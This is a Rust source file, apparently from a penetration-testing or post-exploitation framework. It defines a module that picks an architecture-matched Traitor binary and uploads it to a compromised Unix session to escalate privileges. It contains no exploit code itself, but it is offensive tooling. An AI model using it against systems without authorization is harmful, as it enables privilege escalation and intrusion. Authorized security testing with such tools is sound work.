//! Module: upload Traitor (disabled in OSCP-safe mode).

use std::sync::atomic::{AtomicBool, Ordering};

use crate::core::App;
use crate::error::Result;
use crate::modules::{upload_url, urls, wrong_os, Module};
use crate::session::Os;

/// Upload Traitor for Unix privilege escalation.
pub struct Traitor {
    enabled: AtomicBool,
}

impl Traitor {
    /// Create an enabled module instance.
    pub fn new() -> Self {
        Traitor {
            enabled: AtomicBool::new(true),
        }
    }
}

impl Default for Traitor {
    fn default() -> Self {
        Traitor::new()
    }
}

impl Module for Traitor {
    fn name(&self) -> &'static str {
        "traitor"
    }

    fn category(&self) -> &'static str {
        "Privilege Escalation"
    }

    fn description(&self) -> &'static str {
        "Upload Traitor"
    }

    fn enabled(&self) -> bool {
        self.enabled.load(Ordering::Relaxed)
    }

    fn set_enabled(&mut self, enabled: bool) {
        self.enabled.store(enabled, Ordering::Relaxed);
    }

    fn run(&self, app: &mut App, session_id: u32, _args: &str) -> Result<()> {
        let Some(meta) = app.session_meta(session_id) else {
            return Ok(());
        };
        if meta.os != Some(Os::Unix) {
            return wrong_os(app, "Unix");
        }
        let key = match meta.arch.as_str() {
            "x86_64" => "traitor_amd64",
            "i386" | "i686" => "traitor_386",
            "aarch64" | "arm64" => "traitor_arm64",
            _ => {
                app.logger
                    .error("Traitor: No compatible binary architecture");
                return Ok(());
            }
        };
        if let Some(url) = urls::url(key) {
            upload_url(app, session_id, url, None);
        }
        Ok(())
    }
}
